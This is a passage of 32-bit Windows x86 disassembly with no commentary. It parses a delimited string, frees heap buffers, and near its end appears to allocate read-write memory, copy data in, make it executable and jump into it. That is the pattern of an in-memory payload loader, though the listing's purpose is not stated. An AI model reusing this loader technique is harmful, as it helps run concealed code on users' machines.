000015c0: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000015c4: 89 7c 24 04                mov dword ptr [esp + 4], edi
000015c8: 89 04 24                   mov dword ptr [esp], eax
000015cb: e8 d0 eb ff ff             call 0x1a0
000015d0: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
000015d8: 89 84 24 c4 00 00 00       mov dword ptr [esp + 0xc4], eax
000015df: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000015e6: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
000015ea: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000015ee: 89 7c 24 04                mov dword ptr [esp + 4], edi
000015f2: 89 04 24                   mov dword ptr [esp], eax
000015f5: e8 a6 eb ff ff             call 0x1a0
000015fa: 85 c0                      test eax, eax
000015fc: 74 45                      je 0x1643
000015fe: 89 c5                      mov ebp, eax
00001600: 8d 84 24 c8 00 00 00       lea eax, [esp + 0xc8]
00001607: 89 44 24 08                mov dword ptr [esp + 8], eax
0000160b: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001612: 89 6c 24 04                mov dword ptr [esp + 4], ebp
00001616: 89 04 24                   mov dword ptr [esp], eax
00001619: e8 52 0a 00 00             call 0x2070
0000161e: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001624: 89 6c 24 08                mov dword ptr [esp + 8], ebp
00001628: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001630: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001633: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001636: 89 04 24                   mov dword ptr [esp], eax
00001639: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001640: 83 ec 0c                   sub esp, 0xc
00001643: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
0000164a: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
00001652: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
00001656: 89 5c 24 08                mov dword ptr [esp + 8], ebx
0000165a: 89 7c 24 04                mov dword ptr [esp + 4], edi
0000165e: 89 04 24                   mov dword ptr [esp], eax
00001661: e8 3a eb ff ff             call 0x1a0
00001666: 89 44 24 28                mov dword ptr [esp + 0x28], eax
0000166a: 89 c1                      mov ecx, eax
0000166c: 85 c0                      test eax, eax
0000166e: 74 1e                      je 0x168e
00001670: 8d 84 24 cc 00 00 00       lea eax, [esp + 0xcc]
00001677: 89 4c 24 04                mov dword ptr [esp + 4], ecx
0000167b: 89 44 24 08                mov dword ptr [esp + 8], eax
0000167f: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001686: 89 04 24                   mov dword ptr [esp], eax
00001689: e8 e2 09 00 00             call 0x2070
0000168e: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001695: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
0000169d: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
000016a1: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000016a5: 89 7c 24 04                mov dword ptr [esp + 4], edi
000016a9: 89 04 24                   mov dword ptr [esp], eax
000016ac: e8 ef ea ff ff             call 0x1a0
000016b1: 89 44 24 2c                mov dword ptr [esp + 0x2c], eax
000016b5: 89 c1                      mov ecx, eax
000016b7: 85 c0                      test eax, eax
000016b9: 74 1e                      je 0x16d9
000016bb: 8d 84 24 d0 00 00 00       lea eax, [esp + 0xd0]
000016c2: 89 4c 24 04                mov dword ptr [esp + 4], ecx
000016c6: 89 44 24 08                mov dword ptr [esp + 8], eax
000016ca: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000016d1: 89 04 24                   mov dword ptr [esp], eax
000016d4: e8 97 09 00 00             call 0x2070
000016d9: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000016e0: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
000016e8: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
000016ec: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000016f0: 89 7c 24 04                mov dword ptr [esp + 4], edi
000016f4: 89 04 24                   mov dword ptr [esp], eax
000016f7: e8 a4 ea ff ff             call 0x1a0
000016fc: 89 44 24 30                mov dword ptr [esp + 0x30], eax
00001700: 89 c1                      mov ecx, eax
00001702: 85 c0                      test eax, eax
00001704: 74 1e                      je 0x1724
00001706: 8d 84 24 d4 00 00 00       lea eax, [esp + 0xd4]
0000170d: 89 4c 24 04                mov dword ptr [esp + 4], ecx
00001711: 89 44 24 08                mov dword ptr [esp + 8], eax
00001715: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
0000171c: 89 04 24                   mov dword ptr [esp], eax
0000171f: e8 4c 09 00 00             call 0x2070
00001724: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
0000172b: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
00001733: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
00001737: 89 5c 24 08                mov dword ptr [esp + 8], ebx
0000173b: 89 7c 24 04                mov dword ptr [esp + 4], edi
0000173f: 89 04 24                   mov dword ptr [esp], eax
00001742: e8 59 ea ff ff             call 0x1a0
00001747: 89 44 24 34                mov dword ptr [esp + 0x34], eax
0000174b: 89 c1                      mov ecx, eax
0000174d: 85 c0                      test eax, eax
0000174f: 74 1e                      je 0x176f
00001751: 8d 84 24 d8 00 00 00       lea eax, [esp + 0xd8]
00001758: 89 4c 24 04                mov dword ptr [esp + 4], ecx
0000175c: 89 44 24 08                mov dword ptr [esp + 8], eax
00001760: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001767: 89 04 24                   mov dword ptr [esp], eax
0000176a: e8 01 09 00 00             call 0x2070
0000176f: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001776: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
0000177e: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
00001782: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001786: 89 7c 24 04                mov dword ptr [esp + 4], edi
0000178a: 89 04 24                   mov dword ptr [esp], eax
0000178d: e8 0e ea ff ff             call 0x1a0
00001792: 89 04 24                   mov dword ptr [esp], eax
00001795: e8 96 08 00 00             call 0x2030
0000179a: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
000017a2: 89 84 24 ec 00 00 00       mov dword ptr [esp + 0xec], eax
000017a9: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000017b0: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
000017b4: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000017b8: 89 7c 24 04                mov dword ptr [esp + 4], edi
000017bc: 89 04 24                   mov dword ptr [esp], eax
000017bf: e8 dc e9 ff ff             call 0x1a0
000017c4: 89 04 24                   mov dword ptr [esp], eax
000017c7: 89 44 24 38                mov dword ptr [esp + 0x38], eax
000017cb: e8 60 08 00 00             call 0x2030
000017d0: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
000017d8: 89 84 24 e8 00 00 00       mov dword ptr [esp + 0xe8], eax
000017df: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000017e6: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
000017ea: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000017ee: 89 7c 24 04                mov dword ptr [esp + 4], edi
000017f2: 89 04 24                   mov dword ptr [esp], eax
000017f5: e8 a6 e9 ff ff             call 0x1a0
000017fa: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
00001802: 89 84 24 90 00 00 00       mov dword ptr [esp + 0x90], eax
00001809: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001810: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
00001814: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001818: 89 7c 24 04                mov dword ptr [esp + 4], edi
0000181c: 89 04 24                   mov dword ptr [esp], eax
0000181f: e8 7c e9 ff ff             call 0x1a0
00001824: 89 04 24                   mov dword ptr [esp], eax
00001827: 89 44 24 3c                mov dword ptr [esp + 0x3c], eax
0000182b: e8 00 08 00 00             call 0x2030
00001830: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
00001838: 89 84 24 e4 00 00 00       mov dword ptr [esp + 0xe4], eax
0000183f: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001846: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
0000184a: 89 5c 24 08                mov dword ptr [esp + 8], ebx
0000184e: 89 7c 24 04                mov dword ptr [esp + 4], edi
00001852: 89 04 24                   mov dword ptr [esp], eax
00001855: e8 46 e9 ff ff             call 0x1a0
0000185a: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
00001862: 89 84 24 f4 00 00 00       mov dword ptr [esp + 0xf4], eax
00001869: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001870: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
00001874: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001878: 89 7c 24 04                mov dword ptr [esp + 4], edi
0000187c: 89 04 24                   mov dword ptr [esp], eax
0000187f: e8 1c e9 ff ff             call 0x1a0
00001884: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
0000188c: 89 84 24 f0 00 00 00       mov dword ptr [esp + 0xf0], eax
00001893: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
0000189a: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
0000189e: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000018a2: 89 7c 24 04                mov dword ptr [esp + 4], edi
000018a6: 89 04 24                   mov dword ptr [esp], eax
000018a9: e8 f2 e8 ff ff             call 0x1a0
000018ae: c7 44 24 10 7c 00 00 00    mov dword ptr [esp + 0x10], 0x7c
000018b6: 89 84 24 dc 00 00 00       mov dword ptr [esp + 0xdc], eax
000018bd: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000018c4: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
000018c8: 89 5c 24 08                mov dword ptr [esp + 8], ebx
000018cc: 89 7c 24 04                mov dword ptr [esp + 4], edi
000018d0: 89 04 24                   mov dword ptr [esp], eax
000018d3: e8 c8 e8 ff ff             call 0x1a0
000018d8: 89 84 24 94 00 00 00       mov dword ptr [esp + 0x94], eax
000018df: eb 67                      jmp 0x1948
000018e1: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
000018e8: 8d 84 84 98 00 00 00       lea eax, [esp + eax*4 + 0x98]
000018ef: 89 6c 24 04                mov dword ptr [esp + 4], ebp
000018f3: 89 44 24 08                mov dword ptr [esp + 8], eax
000018f7: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000018fe: 89 04 24                   mov dword ptr [esp], eax
00001901: e8 6a 07 00 00             call 0x2070
00001906: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
0000190c: 89 6c 24 08                mov dword ptr [esp + 8], ebp
00001910: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001918: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
0000191b: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
0000191e: 89 04 24                   mov dword ptr [esp], eax
00001921: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001928: 83 ec 0c                   sub esp, 0xc
0000192b: 8b 84 24 e0 00 00 00       mov eax, dword ptr [esp + 0xe0]
00001932: 8b 94 84 98 00 00 00       mov edx, dword ptr [esp + eax*4 + 0x98]
00001939: 80 3a 7c                   cmp byte ptr [edx], 0x7c
0000193c: 74 51                      je 0x198f
0000193e: 83 c0 01                   add eax, 1
00001941: 89 84 24 e0 00 00 00       mov dword ptr [esp + 0xe0], eax
00001948: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
0000194f: c7 44 24 10 2c 00 00 00    mov dword ptr [esp + 0x10], 0x2c
00001957: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
0000195b: 89 5c 24 08                mov dword ptr [esp + 8], ebx
0000195f: 89 7c 24 04                mov dword ptr [esp + 4], edi
00001963: 89 04 24                   mov dword ptr [esp], eax
00001966: e8 35 e8 ff ff             call 0x1a0
0000196b: 89 c5                      mov ebp, eax
0000196d: 8b 84 24 e0 00 00 00       mov eax, dword ptr [esp + 0xe0]
00001974: 85 ed                      test ebp, ebp
00001976: 0f 85 6c ff ff ff          jne 0x18e8
0000197c: 8b b4 84 94 00 00 00       mov esi, dword ptr [esp + eax*4 + 0x94]
00001983: 89 34 24                   mov dword ptr [esp], esi
00001986: e8 65 0b 00 00             call 0x24f0
0000198b: c6 04 06 00                mov byte ptr [esi + eax], 0
0000198f: 8b 44 24 24                mov eax, dword ptr [esp + 0x24]
00001993: 89 84 24 f8 00 00 00       mov dword ptr [esp + 0xf8], eax
0000199a: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
000019a1: 89 04 24                   mov dword ptr [esp], eax
000019a4: e8 17 f0 ff ff             call 0x9c0
000019a9: 8b 94 24 c0 00 00 00       mov edx, dword ptr [esp + 0xc0]
000019b0: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
000019b6: 89 54 24 08                mov dword ptr [esp + 8], edx
000019ba: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
000019c2: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
000019c5: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
000019c8: 89 04 24                   mov dword ptr [esp], eax
000019cb: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
000019d2: 83 ec 0c                   sub esp, 0xc
000019d5: 8b 94 24 c4 00 00 00       mov edx, dword ptr [esp + 0xc4]
000019dc: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
000019e2: 89 54 24 08                mov dword ptr [esp + 8], edx
000019e6: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
000019ee: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
000019f1: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
000019f4: 89 04 24                   mov dword ptr [esp], eax
000019f7: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
000019fe: 83 ec 0c                   sub esp, 0xc
00001a01: 8b 94 24 c8 00 00 00       mov edx, dword ptr [esp + 0xc8]
00001a08: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001a0e: 89 54 24 08                mov dword ptr [esp + 8], edx
00001a12: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001a1a: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001a1d: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001a20: 89 04 24                   mov dword ptr [esp], eax
00001a23: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001a2a: 83 ec 0c                   sub esp, 0xc
00001a2d: 8b 94 24 cc 00 00 00       mov edx, dword ptr [esp + 0xcc]
00001a34: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001a3a: 89 54 24 08                mov dword ptr [esp + 8], edx
00001a3e: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001a46: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001a49: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001a4c: 89 04 24                   mov dword ptr [esp], eax
00001a4f: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001a56: 83 ec 0c                   sub esp, 0xc
00001a59: 8b 94 24 d0 00 00 00       mov edx, dword ptr [esp + 0xd0]
00001a60: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001a66: 89 54 24 08                mov dword ptr [esp + 8], edx
00001a6a: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001a72: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001a75: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001a78: 89 04 24                   mov dword ptr [esp], eax
00001a7b: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001a82: 83 ec 0c                   sub esp, 0xc
00001a85: 8b 94 24 d4 00 00 00       mov edx, dword ptr [esp + 0xd4]
00001a8c: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001a92: 89 54 24 08                mov dword ptr [esp + 8], edx
00001a96: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001a9e: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001aa1: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001aa4: 89 04 24                   mov dword ptr [esp], eax
00001aa7: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001aae: 83 ec 0c                   sub esp, 0xc
00001ab1: 8b 94 24 d8 00 00 00       mov edx, dword ptr [esp + 0xd8]
00001ab8: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001abe: 89 54 24 08                mov dword ptr [esp + 8], edx
00001ac2: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001aca: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001acd: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001ad0: 89 04 24                   mov dword ptr [esp], eax
00001ad3: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001ada: 83 ec 0c                   sub esp, 0xc
00001add: 8b 7c 24 38                mov edi, dword ptr [esp + 0x38]
00001ae1: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001ae7: 89 7c 24 08                mov dword ptr [esp + 8], edi
00001aeb: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001af3: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001af6: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001af9: 89 04 24                   mov dword ptr [esp], eax
00001afc: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001b03: 83 ec 0c                   sub esp, 0xc
00001b06: 8b 94 24 90 00 00 00       mov edx, dword ptr [esp + 0x90]
00001b0d: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001b13: 89 54 24 08                mov dword ptr [esp + 8], edx
00001b17: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001b1f: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001b22: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001b25: 89 04 24                   mov dword ptr [esp], eax
00001b28: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001b2f: 83 ec 0c                   sub esp, 0xc
00001b32: 8b 4c 24 3c                mov ecx, dword ptr [esp + 0x3c]
00001b36: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001b3c: 89 4c 24 08                mov dword ptr [esp + 8], ecx
00001b40: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001b48: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001b4b: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001b4e: 89 04 24                   mov dword ptr [esp], eax
00001b51: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001b58: 83 ec 0c                   sub esp, 0xc
00001b5b: 8b 94 24 f4 00 00 00       mov edx, dword ptr [esp + 0xf4]
00001b62: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001b68: 89 54 24 08                mov dword ptr [esp + 8], edx
00001b6c: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001b74: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001b77: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001b7a: 89 04 24                   mov dword ptr [esp], eax
00001b7d: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001b84: 83 ec 0c                   sub esp, 0xc
00001b87: 8b 94 24 f0 00 00 00       mov edx, dword ptr [esp + 0xf0]
00001b8e: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001b94: 89 54 24 08                mov dword ptr [esp + 8], edx
00001b98: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001ba0: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001ba3: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001ba6: 89 04 24                   mov dword ptr [esp], eax
00001ba9: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001bb0: 83 ec 0c                   sub esp, 0xc
00001bb3: 8b 94 24 dc 00 00 00       mov edx, dword ptr [esp + 0xdc]
00001bba: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001bc0: 89 54 24 08                mov dword ptr [esp + 8], edx
00001bc4: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001bcc: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001bcf: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001bd2: 89 04 24                   mov dword ptr [esp], eax
00001bd5: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001bdc: 83 ec 0c                   sub esp, 0xc
00001bdf: 8b 94 24 94 00 00 00       mov edx, dword ptr [esp + 0x94]
00001be6: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001bec: 89 54 24 08                mov dword ptr [esp + 8], edx
00001bf0: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001bf8: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001bfb: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001bfe: 89 04 24                   mov dword ptr [esp], eax
00001c01: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001c08: 83 ec 0c                   sub esp, 0xc
00001c0b: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001c11: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001c15: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001c1d: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001c20: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001c23: 89 04 24                   mov dword ptr [esp], eax
00001c26: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001c2d: 83 ec 0c                   sub esp, 0xc
00001c30: 8b 7c 24 28                mov edi, dword ptr [esp + 0x28]
00001c34: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001c3a: 89 7c 24 08                mov dword ptr [esp + 8], edi
00001c3e: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001c46: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001c49: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001c4c: 89 04 24                   mov dword ptr [esp], eax
00001c4f: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001c56: 83 ec 0c                   sub esp, 0xc
00001c59: 8b 4c 24 2c                mov ecx, dword ptr [esp + 0x2c]
00001c5d: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001c63: 89 4c 24 08                mov dword ptr [esp + 8], ecx
00001c67: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001c6f: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001c72: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001c75: 89 04 24                   mov dword ptr [esp], eax
00001c78: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001c7f: 83 ec 0c                   sub esp, 0xc
00001c82: 8b 7c 24 30                mov edi, dword ptr [esp + 0x30]
00001c86: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001c8c: 89 7c 24 08                mov dword ptr [esp + 8], edi
00001c90: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001c98: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001c9b: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001c9e: 89 04 24                   mov dword ptr [esp], eax
00001ca1: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001ca8: 83 ec 0c                   sub esp, 0xc
00001cab: 8b 74 24 34                mov esi, dword ptr [esp + 0x34]
00001caf: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001cb5: 89 74 24 08                mov dword ptr [esp + 8], esi
00001cb9: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001cc1: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001cc4: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001cc7: 89 04 24                   mov dword ptr [esp], eax
00001cca: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001cd1: 83 ec 0c                   sub esp, 0xc
00001cd4: 8b 84 24 e0 00 00 00       mov eax, dword ptr [esp + 0xe0]
00001cdb: 85 c0                      test eax, eax
00001cdd: 7e 41                      jle 0x1d20
00001cdf: 31 db                      xor ebx, ebx
00001ce1: 8d b4 26 00 00 00 00       lea esi, [esi]   ; GAS-encoding override (exact bytes)
00001ce8: 8b 94 9c 98 00 00 00       mov edx, dword ptr [esp + ebx*4 + 0x98]
00001cef: 83 c3 01                   add ebx, 1
00001cf2: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001cf8: 89 54 24 08                mov dword ptr [esp + 8], edx
00001cfc: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001d04: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001d07: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001d0a: 89 04 24                   mov dword ptr [esp], eax
00001d0d: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001d14: 83 ec 0c                   sub esp, 0xc
00001d17: 39 9c 24 e0 00 00 00       cmp dword ptr [esp + 0xe0], ebx
00001d1e: 7f c8                      jg 0x1ce8
00001d20: 8b 84 24 00 01 00 00       mov eax, dword ptr [esp + 0x100]
00001d27: 8d 74 24 4c                lea esi, [esp + 0x4c]
00001d2b: 8d 5c 24 50                lea ebx, [esp + 0x50]
00001d2f: c7 44 24 18 04 00 00 00    mov dword ptr [esp + 0x18], 4
00001d37: c7 44 24 14 00 30 00 00    mov dword ptr [esp + 0x14], 0x3000
00001d3f: 89 44 24 4c                mov dword ptr [esp + 0x4c], eax
00001d43: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001d4a: 89 74 24 10                mov dword ptr [esp + 0x10], esi
00001d4e: c7 44 24 0c 00 00 00 00    mov dword ptr [esp + 0xc], 0
00001d56: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001d5a: c7 44 24 04 ff ff ff ff    mov dword ptr [esp + 4], 0xffffffff
00001d62: 89 04 24                   mov dword ptr [esp], eax
00001d65: c7 44 24 50 00 00 00 00    mov dword ptr [esp + 0x50], 0
00001d6d: e8 de 08 00 00             call 0x2650
00001d72: 85 c0                      test eax, eax
00001d74: 0f 88 a2 00 00 00          js 0x1e1c
00001d7a: 8b 44 24 50                mov eax, dword ptr [esp + 0x50]
00001d7e: 85 c0                      test eax, eax
00001d80: 0f 84 85 00 00 00          je 0x1e0b
00001d86: 8b 94 24 00 01 00 00       mov edx, dword ptr [esp + 0x100]
00001d8d: 89 04 24                   mov dword ptr [esp], eax
00001d90: 89 54 24 08                mov dword ptr [esp + 8], edx
00001d94: 8b 94 24 fc 00 00 00       mov edx, dword ptr [esp + 0xfc]
00001d9b: 89 54 24 04                mov dword ptr [esp + 4], edx
00001d9f: e8 6c 06 00 00             call 0x2410
00001da4: 8b 94 24 fc 00 00 00       mov edx, dword ptr [esp + 0xfc]
00001dab: 64 a1 18 00 00 00          mov eax, dword ptr fs:[0x18]
00001db1: 89 54 24 08                mov dword ptr [esp + 8], edx
00001db5: c7 44 24 04 00 00 00 00    mov dword ptr [esp + 4], 0
00001dbd: 8b 40 30                   mov eax, dword ptr [eax + 0x30]
00001dc0: 8b 40 18                   mov eax, dword ptr [eax + 0x18]
00001dc3: 89 04 24                   mov dword ptr [esp], eax
00001dc6: ff 94 24 28 01 00 00       call dword ptr [esp + 0x128]
00001dcd: 83 ec 0c                   sub esp, 0xc
00001dd0: 8d 44 24 54                lea eax, [esp + 0x54]
00001dd4: c7 44 24 10 20 00 00 00    mov dword ptr [esp + 0x10], 0x20
00001ddc: 89 44 24 14                mov dword ptr [esp + 0x14], eax
00001de0: 8d 84 24 90 00 00 00       lea eax, [esp + 0x90]
00001de7: 89 74 24 0c                mov dword ptr [esp + 0xc], esi
00001deb: 89 5c 24 08                mov dword ptr [esp + 8], ebx
00001def: c7 44 24 04 ff ff ff ff    mov dword ptr [esp + 4], 0xffffffff
00001df7: 89 04 24                   mov dword ptr [esp], eax
00001dfa: c7 44 24 54 00 00 00 00    mov dword ptr [esp + 0x54], 0
00001e02: e8 f9 08 00 00             call 0x2700
00001e07: ff 54 24 50                call dword ptr [esp + 0x50]
00001e0b: c7 04 24 00 00 00 00       mov dword ptr [esp], 0
00001e12: ff 94 24 1c 01 00 00       call dword ptr [esp + 0x11c]
00001e19: 83 ec 04                   sub esp, 4
00001e1c: 83 c4 7c                   add esp, 0x7c
00001e1f: 5b                         pop ebx
00001e20: 5e                         pop esi
00001e21: 5f                         pop edi
00001e22: 5d                         pop ebp
00001e23: c3                         ret
00001e24: 90                         nop
00001e25: 90                         nop
00001e26: 90                         nop
00001e27: 90                         nop
00001e28: 90                         nop
00001e29: 90                         nop
00001e2a: 90                         nop
00001e2b: 90                         nop
00001e2c: 90                         nop
00001e2d: 90                         nop
00001e2e: 90                         nop
00001e2f: 90                         nop
00001e30: 57                         push edi
00001e31: 31 c0                      xor eax, eax
00001e33: b9 45 00 00 00             mov ecx, 0x45
